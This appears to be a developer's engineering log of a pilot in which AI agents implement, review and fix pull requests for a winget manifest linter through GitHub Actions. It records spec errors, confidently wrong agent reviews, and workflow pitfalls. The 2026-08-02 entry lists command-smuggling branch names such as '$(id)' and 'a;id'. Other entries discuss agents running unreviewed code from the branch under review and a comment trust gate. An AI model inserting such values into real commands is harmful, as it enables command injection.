set contained only `github-actions[bot]`, the **REST** spelling. GraphQL spells the same account
differently. Left unfixed, review would have silently discarded its own agent's comments and the
review→fix handoff would have quietly done nothing. Found by smoke-testing the real query against
PR jeffwlawson/winget-manifest-lint#43 before shipping, not by reading the code. Both spellings are now listed.

**3. Two gaps found by asking a plain question.** "Will it read comments and replies I add?"
turned out to have an asymmetric answer: `agent:fix` read all four PR comment surfaces, but
`agent:review` read only conversation comments — so a re-review was blind to inline notes left on
the previous one and would repeat itself. Both now use the shared fetch. The question was worth
more than the code review that preceded it.

Also added `docs/parity.md`: every CVM feature tracked side by side, with deliberate omissions
(❌) distinguished from not-yet-done (📋). The point is that a gap should be a visible decision,
not an accident discovered later.

---

## 2026-07-23 — The full cycle runs: implement → review → fix, no human in the middle

Issue jeffwlawson/winget-manifest-lint#13 (`nested-installer-compatibility`, class 2) travelled all three workflows in sequence
with no intervention at any stage. `agent:fix` had never run before.

| Stage | Result |
|---|---|
| `agent:implement` | PR jeffwlawson/winget-manifest-lint#46 — rule, three-file fixture, tests |
| `agent:review` | flagged helper duplication with a silent-drift risk |
| `agent:fix` | hoisted the shared helpers into `manifest.ts` |

**The review found something no test could.** Both rules were individually correct, so no fixture
and no corpus run would ever have flagged them. What it spotted was that `ARCHIVE_TYPES` — the set
encoding *which InstallerTypes winget unpacks rather than runs* — was defined in **two** places,
in `installer-entry-unique.ts` and again in the new rule. Add a second archive type someday and one
rule updates while the other silently does not. A maintainability failure with no present-day
symptom, which is exactly the category automated checks cannot reach: fixtures test behaviour, the
corpus tests behaviour against real data, and neither has an opinion about duplication.

### …and the review was confidently, specifically wrong about correctness

Unprompted, the review also argued the rule was corpus-safe:

> The converse check (nested fields on a non-archive) is a real winget-cli error, and since winget
> itself rejects such manifests they cannot appear in the known-good corpus, so it will not produce
> false positives.

That is the oracle's own premise, reasoned about by an agent nobody asked to think about it — and
**both of its claims are false.** The corpus then failed with **13 errors**, all from that check.

Ground truth, `winget-cli/src/AppInstallerCommonCore/Manifest/ManifestValidation.cpp:323`: the
entire nested-installer validation block is wrapped in `if (IsArchiveType(...))`. Archive types
*require* `NestedInstallerType` and `NestedInstallerFiles`; non-archive types are **not checked at
all**. There is no converse rule. Komac routinely emits `InstallerType: portable` alongside
`NestedInstallerType` and `NestedInstallerFiles` (that is how a portable gets its
`PortableCommandAlias`), and Microsoft accepts it — `Gruntwork.Terragrunt`, `Navidrome`, `TEdit`,
`iLEAPP`, `g-helper` all do exactly this.

The converse check was never a winget rule. **It was invented in issue jeffwlawson/winget-manifest-lint#13 — by me** — and is the
third spec error of the pilot, after the identifier segment count and the installer uniqueness key.

**The lesson, and it is the sharpest one here.** The review's argument was specific, domain-aware,
cited the right mechanism, and read as expert. It was also wrong, and it was wrong *in the same
direction as the spec it was reviewing* — both came from the same mistaken belief about winget.
A reviewer that shares the author's wrong premise cannot catch the error, however carefully it
reasons; it will instead produce a confident justification for it. That is worse than silence,
because it manufactures false assurance.

Worth recording that the human (me) then amplified it: the reasoning was praised as a highlight of
the run before the corpus finished. Plausibility is not evidence. **Only the oracle grounded it** —
and the oracle is the only layer here that consults something outside the team's own beliefs.

**The fix discriminated rather than complied.** The review named four duplicated items. The agent
moved three and **declined the fourth with a reason**: `label` is diagnostic-message presentation
("(none)" for an absent value), not manifest domain knowledge, so it carries no drift risk and
reads better beside the messages it formats. That is the distinction the prompt asks for —
*"do not make a change you believe is wrong just because a comment asked for it"* — actually
exercised rather than merely stated. It also renamed `isArchive` → `isArchiveType` for clarity at
module scope, which nobody requested.

**The detail that is easy to miss:** it edited the *already-merged* `installer-entry-unique.ts` to
import the shared helpers. Extracting only for the new rule would have looked like a fix while
leaving the duplication — and the drift risk — exactly where it was. Removing the risk required
touching code outside the PR's original scope, and it did that without being told.

**What the pilot has demonstrated.** The handoff asked whether a CI-driven agent loop is viable.
Across nine implement runs the agent's code has been correct every time; every failure in the
entire pilot was plumbing. The four mechanisms catch genuinely different classes of problem, and
none subsumes another:

| Mechanism | Catches | Blind to |
|---|---|---|
| `npm run verify` | behaviour contradicting its own tests | anything the spec got wrong |
| corpus oracle | **spec** errors nobody on the team knows are errors | design, duplication, style |
| `agent:review` | **design** problems with no runtime symptom | any error it shares the author's premise about |
| `agent:fix` | acts on findings, with the judgement to decline | whatever was never flagged |

The corpus caught a bug in a rule, then a bug in *its own gate*, and now a spec error that the
review had explicitly certified as safe. The review caught a duplication no test could see.

The non-overlap is the finding — but this run sharpens it. Three of the four layers only ever
check the work against *the team's own beliefs*: tests encode them, review reasons from them, fix
acts on that reasoning. When the belief is wrong, those three agree with each other and produce
confident, mutually-reinforcing justification. **Only the corpus consults something external**, and
it is therefore the only layer that can catch a wrong premise rather than a wrong implementation.
Every spec error in this pilot — all three — was caught by the corpus and by nothing else.

---

## 2026-07-25 — The conversation loop: suggestions, replies, resolution

Closed the gap between "the agents exchange data" and "the agents hold a conversation you can
read." Three features (jeffwlawson/winget-manifest-lint#49, jeffwlawson/winget-manifest-lint#50), then an end-to-end test on PR jeffwlawson/winget-manifest-lint#46 that found a flaw in one.

### A Copilot comparison worth recording

The prompting question was whether our reviews use the same machinery as GitHub Copilot's, since
they look different. **They use the same API.** Copilot posts an ordinary pull request review and
is likewise constrained to `COMMENT` — never approve, never request-changes — which is exactly our
`event: "COMMENT"`. The visible differences: it posts as `copilot-pull-request-reviewer[bot]`, it
occupies the *Reviewers* sidebar because it is a requested reviewer (a GitHub App), and it emits
` ```suggestion ` blocks. Only the last is substantive, and it is what we built.

### Design decisions that carried weight

**Only `addressed` resolves; `declined` stays open.** Auto-resolving a decline would let the agent
quietly bury a disagreement. An extra open thread is a far better failure than a silently
dismissed objection.

**Invented thread ids are dropped.** A hallucinated id would not merely fail —
`resolveReviewThread` could close an *unrelated* thread. `filterOutcomes` honours only ids we
actually handed over.

**Suggestions are explicitly not authoritative.** The fix prompt says to verify before applying:
*"a confident reviewer working from a false premise produces a tidy patch that is still wrong."*
That is jeffwlawson/winget-manifest-lint#46's lesson encoded, and it matters more once suggestions arrive looking ready to apply —
prose invites scrutiny, a patch invites a click.

**Introspect before designing.** Checking the GraphQL schema first showed both
`addPullRequestReviewThreadReply` and `resolveReviewThread` key on the **thread node id**, which
deleted a planned REST `databaseId` mapping layer entirely.

### The test, and what it caught

PR jeffwlawson/winget-manifest-lint#46 was usefully messy: four unresolved threads, two of them *outdated*, two saying the same
thing. The review produced a correctly-ranged multi-line suggestion (`87-88`); the fix applied it,
replied to all four threads, and resolved two.

**Flaw found — the schema was too narrow.** `addressed` was documented as *"the code was changed
to satisfy the comment."* The two already-satisfied threads were therefore classified `declined`,
which by design leaves them **open forever** — reviving the exact accumulation this machinery
exists to prevent. The agent followed the spec correctly; the spec was wrong. Fixed by making the
test *"is anything still outstanding?"* rather than *"did I personally change something?"*.

That is the **fourth** spec error of the pilot with the same signature: a definition narrower than
the world it describes, written confidently, caught only by running it.

**Second, smaller catch.** The fix reflowed the suggestion rather than pasting it — correct
behaviour — but justified it as preventing the sentence "being truncated." Checking the diff, the
suggestion would have applied cleanly; nothing would have truncated. Right action, wrong reason.
Worth recording precisely because a good outcome hid a bad justification — the same failure mode
that produced the 13 corpus false positives.

### An operational trap, found while setting the test up

`pull_request_target` takes the **workflow YAML** from the base branch, but the job checks out the
**PR head** — so `.sandcastle/` runner scripts come from the PR branch. An agent PR opened before
a script change keeps running the *old* scripts, silently, with no error. jeffwlawson/winget-manifest-lint#46 needed `main` merged
into it before the test meant anything.

That is a standing hazard for every in-flight agent PR after any `.sandcastle/` change, and a
concrete argument for `agent-update-branch` (`parity.md` §1), whose whole job is refreshing stale
PR branches.

---

## 2026-07-25 — `agent-update-branch`, and testing the path I nearly skipped

Built the workflow that refreshes a stale PR branch (jeffwlawson/winget-manifest-lint#52), for a reason that had already bitten:
`pull_request_target` takes the **workflow YAML from the base branch** but checks out the **PR
head**, so a PR opened before a `.sandcastle/` change keeps running the *old* runner scripts —
silently, with no error. jeffwlawson/winget-manifest-lint#46 needed `main` merged in by hand before its test meant anything.

Design copied from CVM and worth keeping: **the workflow does the merge in bash and calls the
agent only when git reports conflicts.** Most refreshes are clean, so the common path skips node,
`npm ci` and the Claude install entirely.

### The reasoning error worth recording

The PR description originally argued for waiting to hit a real conflict rather than manufacturing
one. That was wrong, and wrong in a specific way: it ran together *"can a synthetic conflict test
the agent's judgement?"* (no, not convincingly) and *"can it test the plumbing?"* (yes,
completely), then let the first answer excuse skipping both. The plumbing — the whole
`update-branch.ts` runner, the extraction, and the two guards against pushing a half-finished
merge — had **never executed once**, and is both the likelier thing to be broken and much worse
to discover during a genuine merge crisis.

It took being asked "what does *the conflict path is untested* mean?" to notice. Writing a
limitation down is not the same as having thought about it.

### The test

Manufactured a real conflict with no throwaway commits on `main`: a branch editing `parity.md` §9
one way, while jeffwlawson/winget-manifest-lint#52 rewrote the same section another way. Every guard behaved — conflict detected,
runner executed, `npm run verify` run (116 tests), merge **committed**, nothing half-finished
pushed.

**The resolution was better than a hand-merge would have been.** The stale branch still listed
`agent-update-branch` as 📋 and conversational replies as ❌. Naively "preserving both sides" —
the obvious reading of the prompt's own instruction — would have **re-listed shipped features as
future work**: textually a clean merge, semantically wrong. The agent noticed jeffwlawson/winget-manifest-lint#52 had shipped
them, folded them into the done-list, and applied the other side's value-per-risk ranking to only
what genuinely remained. It also volunteered what it had traded away.

That is exactly the failure class the prompt warns about ("taking both compiles and is still
wrong"), and the first evidence that the warning does work.

The salvaged §9 was kept — throwing away a verified improvement to preserve a fixture's throwaway
status would have been tidiness for its own sake.

---

## 2026-07-25 — Batching three issues, and the parity doc drifting

Ran jeffwlawson/winget-manifest-lint#9, jeffwlawson/winget-manifest-lint#10 and jeffwlawson/winget-manifest-lint#11 concurrently to answer the open batching question.

**The implement phase batches cleanly.** Three runs in parallel, no interference — the per-issue
concurrency groups did their job — and all three came back green on `verify` *and* corpus.

**The predicted registry conflict mostly did not happen**, and the reason is worth keeping. The
registry is alphabetised, so the three new entries inserted at *different* points
(`architectureEnum` at the top, the other two mid-list). Git merges distant insertions without
complaint; only neighbours collide. The final registry came out correctly ordered with all nine
rules. So the batching cost scales with how *adjacent* the new names are, not with how many PRs
there are — cheaper than predicted.

**One agent reached outside its issue, correctly.** The `architecture-enum` run also hoisted
`canonicalArchitecture()` into `manifest.ts` and applied it to the already-merged
`installer-entry-unique`, which had been keying on the raw string — so `x64` and `X64` read as
different installers and a genuine duplicate would have slipped through. A latent false negative
in merged code, found while implementing something else, fixed following the shared-helper pattern
the `ARCHIVE_TYPES` hoist established. The corpus stayed green, which is the part that mattered:
tightening a uniqueness key can only ever produce *more* diagnostics, so a red corpus would have
meant the fix was wrong.

### The parity doc drifted, which is the more interesting failure

`docs/parity.md` exists to make every gap a visible decision. It had gone stale in three places —
§1 still said "3 of CVM's 8 workflows" after `agent-update-branch` shipped, and §4 still marked
thread replies ❌ after jeffwlawson/winget-manifest-lint#50 shipped them — **while §9 listed that same feature as done**. The
document contradicted itself.

That is worse than merely out of date, because a parity table is consulted precisely when nobody
remembers the answer, so a wrong row reads as authoritative. The lesson is not "remember to update
the doc" — it is that a doc recording *decisions* has to be updated in the change that makes the
decision, not in a later tidy-up. A note to that effect is now in §1.

Worth noting what did *not* drift: this file. An append-only log cannot go stale, because nothing
in it claims to describe the present. Only "Pending" can rot, which is why it stays short.

---

## 2026-08-01 — Pointing the loop at its own plumbing, and a spec that asked for the impossible

Issue jeffwlawson/winget-manifest-lint#63 asked for tests covering two untested functions in the agent loop itself: the author
trust gate (`isTrustedAuthor`) and the diff-line allow-list (`parseDiffLines`). **The first agent
run in this pilot on code that is not the linter.** It went green with no intervention, found a
real bug, and exposed a structural limit in the workflow that nobody had noticed.

### The constraint held, and it was a load-bearing one

The issue forbade any change under `.sandcastle/`, `src/`, or `.github/` — tests only. That is not
tidiness. `agent-review.yml` and `agent-implement-pr.yml` use `pull_request_target`, which takes
the workflow YAML from the base branch but checks out the **PR head**, so the review and fix agents
execute the `.sandcastle/` code *from the branch under review*. Editing `common.ts` there would
have had the review agent running its own unreviewed changes to the trust gate that decides which
comments it is allowed to read.

The obvious shortcut was available and declined: `pr-feedback.ts` has two private helpers (`render`,
`anchorOf`) that would be trivially testable if exported, and exporting them is both a production
change and precisely the "improvised test seam" the implement prompt warns against. The agent
tested neither and said why.

### The bug it found, and the half it nearly buried

`parseDiffLines` splits the diff on `\n`. A `git diff` ends with a newline, so the final element is
an empty string, and the parser's blank-context branch (`line === ""`) counts it — appending one
phantom line to whichever file it was last pointed at.

The agent surfaced this via the deleted-file case the issue asked about: `+++ /dev/null` does not
match the `+++ b/` prefix, so `currentFile` is never repointed, the deletion's `@@ -1,2 +0,0 @@`
header resets the counter to `0`, and the trailing empty string lands on the *previous* file as
line 0. It documented the behaviour, declined to fix it as instructed, and named the mechanism
correctly.

But it filed the *harmless* half as the finding. Line 0 is unreachable — no reviewer emits it. The
same defect in an ordinary diff with no deletion anywhere produces `{1,2,3,4}` for a three-line
file: **one line past the end of the last file**, which is exactly the anchor a reviewer commenting
on a trailing addition would produce. That one is reachable, and the consequence is the silent
failure the allow-list exists to prevent — GitHub rejects the *entire* review if one comment lands
off-diff, so it posts nothing, with no error.

The agent did identify the general mechanism, in its file-header comment, and chose membership
checks (`.has(n)`) over exact set equality specifically so the artifact would not muddy unrelated
assertions. Defensible. But the reachable variant stayed prose in a comment while the unreachable
one got a named test. **The review agent then caught it** — unprompted, correctly classified as
"the same defect class … both stem from counting the trailing empty string," and correctly scoped
as pre-existing and out of scope. Independently reached, and it matches what a hand-trace of the
parser produces. Became jeffwlawson/winget-manifest-lint#65, fixed in jeffwlawson/winget-manifest-lint#66 the same day.

### The spec that flagged its own limit, and got a better answer for it

jeffwlawson/winget-manifest-lint#65 is the first spec in this pilot to state an uncertainty instead of resolving it. Ground truth
established that `git diff` emits an empty context line as a single space (verified with `cat -A`),
so within this codebase the `line === ""` branch has no legitimate input at all. The obvious spec
would have said "delete the branch." Instead it said the evidence establishes the branch is
unreachable *here*, does **not** establish it is safe to delete everywhere — some tools strip a
`" "` context line to `""` — and told the agent to weigh that and pick a fix it could defend.

It kept the branch and stripped exactly one trailing newline before the split, killing the phantom
element while leaving the defensive path intact. Verified by hand across three cases: the ordinary
variant (`{1,2,3,4}` → `{1,2,3}`), the deleted-file variant (`{0,1,2,3}` → `{1,2,3}`), and a
whitespace-stripped mid-diff empty context line, which is still counted. It also upgraded the tests
from membership checks to exact set equality — the phantom line was the only reason they were
loose — inverted the `documents a bug` assertion, and added a case for an added line at the true
end of the last file, which is the anchor the bug would have mis-filtered.

Worth separating from the other six entries in this log: those are all cases where a spec asserted
something false with confidence, and the agent faithfully built it. This is the first where a spec
marked the edge of its own knowledge and got back a narrower, better-defended fix than the one it
would have specified. On current evidence, saying "I do not know this part" is cheaper than trying
to be right about everything.

### Silence that could have meant two things

Because jeffwlawson/winget-manifest-lint#66 changes `.sandcastle/`, `pull_request_target` had the review agent filtering its **own**
inline comments through the modified parser. An over-restrictive fix would have posted zero inline
comments — indistinguishable from a review that found nothing. The issue said so explicitly: *do not
read silence as approval on this PR.*

The review posted zero inline comments. The review also argued at length that the fix could not
suppress them, and that argument was correct. It is not what settled it. That was the runner's own
counter in the workflow log —

```
Inline comments: 0 kept of 0 produced.
```

— plus a hand-run of the fixed parser outside CI. Both external to the review's judgement, both
agreeing. This is the jeffwlawson/winget-manifest-lint#46 shape exactly: an agent reasoning about whether its own mechanism is
sound, in a case where being wrong produces the same observable as being right. It happened to be
right. The counter is why we know. **Any workflow whose failure mode is silence needs a
produced-vs-kept counter, not an argument.** That one already existed; it is worth not losing.

### The spec asked for something the agent structurally could not do

Issue jeffwlawson/winget-manifest-lint#63 said the documented bug should also be "called out in the PR description." The review
closed by noting the PR body did not mention it and asking a human to fix that.

The PR body is a hardcoded heredoc in `agent-implement.yml`:

```
Closes #63

Implemented by the `agent:implement` workflow.
```

**The agent has no channel to write the PR description at all.** The instruction was unsatisfiable,
and it routed around it as well as it could by putting the finding in a `DOCUMENTED BUG` comment
inside the test file.

That is the sixth spec error of the pilot, with the same signature as the other five — written
confidently, plausible, narrower than the world it describes. (The fifth is not yet logged; see the
gap note below.) What is new is the failure *mode*: the previous five were wrong about the domain.
This one was wrong about **our own workflow's capabilities** — it assumed a channel the loop does
not have. The review caught the symptom and missed the cause, addressing the fix to a human rather
than noticing that nothing could have satisfied it.

### What that re-rates

`docs/parity.md` §2 called the fixed template "enough for uniform rule PRs", and §9's ranked gap
list did not mention agent-authored PR bodies (CVM's `write-pr`) at all — it was filed as cosmetic
and therefore not worth ranking. That is now wrong, and specifically so: the PR body is the only
channel an agent has for reporting something that is **not code**. This run produced exactly that —
a bug it was told to find and not fix — and had nowhere to put it but a comment inside a test file,
discoverable only by opening it. Not cosmetic; a missing output channel. Both sections updated, and
it now sits at §9.3 — above everything that widens write access, since the workflow already authors
the PR.

Also observed in passing: the PR had to be marked ready by hand before it could be merged, because
review does not call `gh pr ready`. §3 has it as ❌ "trivial to add", and it is — but it is now a
step a human performs on every single agent PR, which is the definition of a gap worth closing.

### The declined thread stayed open, on purpose

Two review comments, both non-blocking. The first (trailing-line defect class) was replied to and
resolved — captured in jeffwlawson/winget-manifest-lint#65, not dropped. The second suggested swapping one trusted bot spelling for
the other because it "would exercise a different code path"; it would not — both are members of the
same `TRUSTED_BOT_LOGINS` set and reach the same `.has()` call. Declined, with the reasoning
written into the thread, and **left open**.

§10's invariant says only `addressed` resolves and a decline stays open so a human can push back.
That rule was written to constrain the *agent*. Applying it to a human decline is the same principle
one level up: the person declining should not also be the person closing the argument. Worth
recording that the invariant generalised without modification.

### Gap in this log

Entries stop at 2026-07-25. Runs for issues jeffwlawson/winget-manifest-lint#19, jeffwlawson/winget-manifest-lint#20 and jeffwlawson/winget-manifest-lint#21 (PRs jeffwlawson/winget-manifest-lint#60, jeffwlawson/winget-manifest-lint#61, jeffwlawson/winget-manifest-lint#62, merged 07-27/28)
are unlogged. jeffwlawson/winget-manifest-lint#21 is the one that matters: review found that `--strict` could not affect the exit
code, because issue jeffwlawson/winget-manifest-lint#21 had specified `1 = diagnostics found`, lumping warnings in with errors —
so promoting warnings to errors changed nothing. The implementation was faithful; the spec was
incoherent. That is the **fifth** spec error, and the first caught by a human reviewer rather than
by the corpus. It is also a case the corpus structurally could not catch: there is no manifest that
exercises a CLI flag's exit code. Worth a proper entry from whoever ran it.

---

## 2026-08-02 — Stacking three PRs, and everything it broke

A day of workflow-side work — mark-ready, an `AGENT_PAT` expiry check, configurable models, a
rename — delivered as a stack of dependent PRs. The features were fine. **The stack was the
expensive part, and it was entirely my doing.**

### Squash-merging a base branch closes its dependents, permanently

PRs jeffwlawson/winget-manifest-lint#67 → jeffwlawson/winget-manifest-lint#68 → jeffwlawson/winget-manifest-lint#70, each based on the one below. Merging jeffwlawson/winget-manifest-lint#67 with `--delete-branch` did three
things at once, only one of which was intended:

1. Merged it. Fine.
2. **Closed jeffwlawson/winget-manifest-lint#68**, because GitHub closes any PR whose base branch is deleted.
3. Made jeffwlawson/winget-manifest-lint#68 **unreopenable** — `Could not open the pull request`, because the base no longer
   exists. Not recoverable; jeffwlawson/winget-manifest-lint#68 was recreated from the same commit as jeffwlawson/winget-manifest-lint#72.

Then squash-merging bit a second time: jeffwlawson/winget-manifest-lint#67's commits were rewritten into one new commit on `main`,
so both stacked branches still carried their own copies and went `CONFLICTING/DIRTY`. Each needed
`git rebase --onto origin/main <old-base-commit>` to drop the duplicates.

The order that works, and which nothing warned about:

1. **Retarget every downstream PR to `main` first**, while its base still exists
2. Rebase each stacked branch onto the new `main` to drop the squashed commits
3. Only then merge and delete

I caught jeffwlawson/winget-manifest-lint#70 in time by retargeting it before deleting its base. jeffwlawson/winget-manifest-lint#68 I did not. The generalisable
part is that `--delete-branch` is not a cleanup flag when anything is stacked — it is a
side-effecting operation on other pull requests, and the side effect is irreversible.

### Stacking then exposed a bug that nothing else would have

`pr-feedback.ts` diffed `main...HEAD`, hardcoded. Every agent PR in the pilot's history had branched
from `main`, so that was indistinguishable from correct — for six weeks.

On a stacked PR it is not. GitHub computes a PR's diff against its **real** base, so the runner's
allow-list would have included the intermediate branch's lines, GitHub would have rejected the
**entire** review, and the result would have looked exactly like a review that found nothing. The
same silent-failure shape as jeffwlawson/winget-manifest-lint#65, from a different cause.

The first stacked PRs in this repo's history were created about twenty minutes before that would
have fired. Worth recording as a category: **a change in working *practice* surfaced a latent code
bug**, and no test, corpus run or review would have found it, because none of them knew the practice
was about to change. Fixed in jeffwlawson/winget-manifest-lint#73, which threads the real base ref through both workflows and tests
the base *selection* rather than re-testing the base-agnostic parser.

### The review predicted a failure that had a live victim

Reviewing jeffwlawson/winget-manifest-lint#74 (which renamed `agent-implement-pr` → `agent-fix`), the review agent flagged something
that is not a defect in the diff at all:

> after this merges the base-branch `agent-fix.yml` will run
> `.sandcastle/agent-workflows/fix/fix.ts` against branches that still only have `implement-pr/`.
> The run dies on module resolution *before* anything writes `failure_reason.txt`

It named the mechanism (`pull_request_target` takes YAML from base, code from head), the
consequence, and the mitigation. **PR jeffwlawson/winget-manifest-lint#73 was open at that moment with `implement-pr/` on its
branch** — a real victim, not a hypothetical. Merging jeffwlawson/winget-manifest-lint#73 first made the problem never exist.

This is a new *kind* of finding for the loop. Every prior review said "this code is wrong." This one
said "this correct change will break something else when it lands," which requires reasoning about
merge order and repository state rather than about the diff. Nothing in the prompt asks for it.

The same review also caught that `parity.md` §8 still marked `agent:update-branch` as 📋 while §1
marked the workflow ✅ and `ADOPTING.md` told adopters the label must exist — reasoning across three
files, only one of which was in the diff, **in the PR whose stated subject was keeping that file
honest**. Third drift in `parity.md`, third time it was caught by something other than the author.

### First Opus 5 run, and a design decision that paid immediately

The model was hardcoded in `claudeAgent()`. It is now `AGENT_MODEL_<WORKFLOW>` → `AGENT_MODEL` →
per-workflow default → global default, with Opus 5 everywhere except `update-branch` (Sonnet 5 — the
one job that reconciles two known texts rather than designing anything).

The default deliberately lives in **code**, not in the four workflow files. That paid off on the
first run: `pull_request_target` took the YAML from `main`, which had no `AGENT_MODEL` wiring yet, so
the env var arrived unset and the runner fell through to its own default. The review ran on Opus 5
**because** the default was not in the YAML. The stale-YAML/fresh-code split that has bitten twice
before worked in our favour for once.

That first Opus 5 review produced four findings, `4 kept of 4 produced`, and all four verified true
on independent checking. Recorded because the pilot's headline result — nine implement runs, agent
code correct every time — was measured on Opus 4.8, and the record should not silently blend two
models.

### The reframe that reordered the backlog

Stated plainly for the first time today: **the linter is the testbed; the agent loop is the
deliverable.** Ranking gaps by "does this repo need it" had been the wrong question.

Re-ranked accordingly: the composite action went from "pure cleanup" to the seam that makes the
toolchain swappable; agent-authored PR bodies went from "cosmetic" to the only channel an agent has
for a non-code finding; and the hardcoded `main` went from a latent bug to a hard blocker. The
output is `docs/ADOPTING.md` — the install checklist, ordered so the silent failures come first,
because all three of the setup traps this pilot hit announce themselves as something else.

### A small discipline that keeps working

Issue jeffwlawson/winget-manifest-lint#75 asserts that git permits shell metacharacters in ref names. Rather than write that from
memory — the habit that produced six spec errors — `git check-ref-format --branch` settled it:
`$(id)`, `a;id`, `a|id`, `a&b` and backticks are all **permitted**; space, `:` and `~` are not. The
table went into the issue. Cost: one command.

---

## 2026-08-07 — Two PRs improving the same doc, and a tiebreaker that only points one way

jeffwlawson/winget-manifest-lint#100 and jeffwlawson/winget-manifest-lint#101 were deliberately paired as the one genuinely parallel-safe batch: disjoint file
sets, no shared code. They ran concurrently and both produced clean, reviewed PRs. Then both
review agents independently flagged the *same* stale row in `docs/ADOPTING.md` §5, both fix agents
acted on it, and the two PRs collided on a file neither issue was about.

### The mechanism, because it will recur

The conflict did not come from either issue's scope. It came from **review judgement calls**. jeffwlawson/winget-manifest-lint#101
was told to add a missing site to the coupling table; its review found the added sentence factually
wrong and the fix corrected it. jeffwlawson/winget-manifest-lint#104's review noticed the whole row had gone stale after jeffwlawson/winget-manifest-lint#71, as a
side observation, and its fix re-derived the entire inventory. Two agents, two different tickets,
one table cell.

So the parallel-safety check that mattered was not "do these issues touch the same files" — that
was true and still insufficient. It was "**can the review agents reach the same file**", and every
review can reach every doc. Disjoint scopes do not imply disjoint diffs once reviews are in the
loop. On a repo where `parity.md` and `ADOPTING.md` are consulted by every ticket, they are the
registry, and they behave exactly like `src/rules/index.ts`.

### Which is why the update-branch tiebreaker matters here

`update-branch/prompt.md` resolves incompatible sides by favouring **the one matching this PR's
stated goal**. That is a *directional* rule, not a quality one, and the asymmetry is real:

- Refreshing jeffwlawson/winget-manifest-lint#103 against a merged jeffwlawson/winget-manifest-lint#104: jeffwlawson/winget-manifest-lint#103's goal *is* improving that row, so goal-alignment and
  quality point the same way.
- Refreshing jeffwlawson/winget-manifest-lint#104 against a merged jeffwlawson/winget-manifest-lint#103: jeffwlawson/winget-manifest-lint#104's goal is the base-ref fix. Its better, re-derived row
  arrived from a review side-note, so under the stated rule the stronger text has the *weaker*
  claim.

Two things make this worse than an ordinary conflict. `npm run verify` is **blind** to it — it
typechecks and runs tests, and cannot evaluate a Markdown table, so the gate that catches a bad
`src/rules/index.ts` merge gives zero signal here. And "preserve both wherever possible" is
actively wrong for a prose inventory: two merged site-lists produce a row that reads fine and
double-counts. The prompt warns about textually-trivial-but-semantically-real conflicts using the
*code* example; the prose case is the same failure with no test behind it.

**Recorded, not fixed.** This is one predicted collision, not an observed bad resolution — building
a new tiebreaker now would be designing against a hypothesis, the same reasoning that left stale-script
detection unbuilt. The levers if it does resolve badly, in order: merge the fuller PR first;
raise `AGENT_MODEL_UPDATE_BRANCH` (`common.ts:56-62` already nominates this row as the first thing
to suspect); resolve one table cell by hand. Only after a real failure is there a ticket worth
writing.

**Outcome, same day:** jeffwlawson/winget-manifest-lint#104 merged first and jeffwlawson/winget-manifest-lint#103 was refreshed with `agent:update-branch`. Sonnet
resolved it correctly — kept `main`'s re-derived row wholesale and folded this branch's
hard-error correction into the same parenthetical. The part worth recording is what it noticed
unprompted: line 175's "with the one exception called out above" was **not** in the conflict, but
depends on the conflicted row to supply that exception. Taking the incoming row wholesale — the
obvious move — would have left that sentence pointing at nothing, and neither `verify` nor a human
skim would have caught it. It reasoned about a non-conflicted line's dependency on a conflicted
one, which is more than the prompt asks for. Note this does **not** exercise the asymmetry above:
the two sides were compatible corrections to one sentence, so "preserve both wherever possible"
applied and the goal-alignment tiebreaker was never reached. The gap is still open; it just needs
genuinely incompatible sides to appear.

**And the tiebreaker is inherited, not local.** Checked on 2026-08-07 against Matt Pocock's
`resolving-merge-conflicts` skill, added upstream since this loop was written: its policy is ours
point for point — preserve both intents where possible, fall back to the side matching the merge's
stated goal, record what was traded, never invent behaviour, always resolve rather than `--abort`,
read commit messages and linked issues for intent, then verify. So `update-branch/prompt.md` needs
no revision, and the asymmetry above is a property of the upstream policy rather than a defect
here. If it ever costs something real, the finding belongs upstream. Ours remains a superset: it
adds the semantic-versus-textual warning naming `src/rules/index.ts`, the "commit anyway and make
the failure the first line" rule, and the no-push/no-label/no-comment boundary.

### The fix agents were the best output of the round

Six threads across the two PRs, all addressed, all resolved, no declines — and none of the six was
a compliant application of the suggestion.

- jeffwlawson/winget-manifest-lint#103 took the blocking suggestion but *narrowed* it, writing "the only **unconditional** `main` in
  a runner" because `pr-feedback.ts:101` hardcodes one too, as a fallback the reviewer's wording had
  flattened.
- jeffwlawson/winget-manifest-lint#103 chose the harder of two offered options — deriving the `issues: write` check from
  `workflowFiles` minus an exempt set, rather than narrowing the `parity.md` sentence to match the
  weaker check — and proved it by planting `issues: write` in `ci.yml`, a file the old allowlist
  never covered.
- jeffwlawson/winget-manifest-lint#104, asked to either widen a test's pattern or rename it to match, widened — and found that
  `runBlockLines` only tracked `run: |` block scalars, so `agent-review.yml:74`'s inline `run:`
  fetch, *the exact line jeffwlawson/winget-manifest-lint#71 fixed*, was exempt from all three workflow tests. Including the
  empty-expression guard that exists because `agent-fix.yml` was down for two days.
- jeffwlawson/winget-manifest-lint#104 re-derived the coupling inventory rather than patching it and added a site the reviewer had
  missed, `implement/implement.ts:56`.

The pattern worth keeping: **neither agent took a reviewer's premise on trust**, and both verified
by injecting a regression and watching it fail rather than by asserting. jeffwlawson/winget-manifest-lint#104 explicitly checked
that `runWithExtraction` drops `promptArgs` before agreeing that templating could not reach
`extraction.md`.

### The first decline, and it was the right one

jeffwlawson/winget-manifest-lint#105 (concurrency + preflight parity) produced the pilot's first `declined` thread. Worth recording
because the decline mechanism has existed since jeffwlawson/winget-manifest-lint#49/jeffwlawson/winget-manifest-lint#50 and had never fired — every prior round
addressed everything.

The review argued that `refuse()` adds `agent:blocked` for the stale-head case too, labelling a PR
whose fix had just succeeded: healthy, green, and wearing the label the pipeline uses for failure.
Plausible, specific, and wrong on its premise — `ADOPTING.md:128` defines the label as "A run failed
**or was refused**; needs human attention", so a refusal is inside its stated meaning.

The agent declined on three grounds, and the second is the one that matters: `refuse()` also
*consumes* `agent:review`, so dropping the `agent:blocked` add leaves a PR with no trigger label, no
review, and nothing saying either — the exact silent-failure shape the ticket exists to close. A red
label on a green PR is noise; an unreviewed PR that looks finished is the failure. It also inverted
the reviewer's stickiness worry correctly: this refusal is self-clearing, because the remedy it
prints is re-adding `agent:review` and `Transition labels` strips `agent:blocked` on entry. The
closed/merged refusal is the sticky one.

A fourth argument neither side made settles it: consuming `agent:review` is what makes recovery work
at all. Because the label was removed, re-adding it fires a fresh `labeled` event — had the workflow
left it in place, recovery would need remove-then-re-add, the trap jeffwlawson/winget-manifest-lint#100 hit the same day.

What makes this a good decline rather than a lucky one: the same round *addressed* the two findings
that were correct, including a real regression the collapse had introduced. It declined the
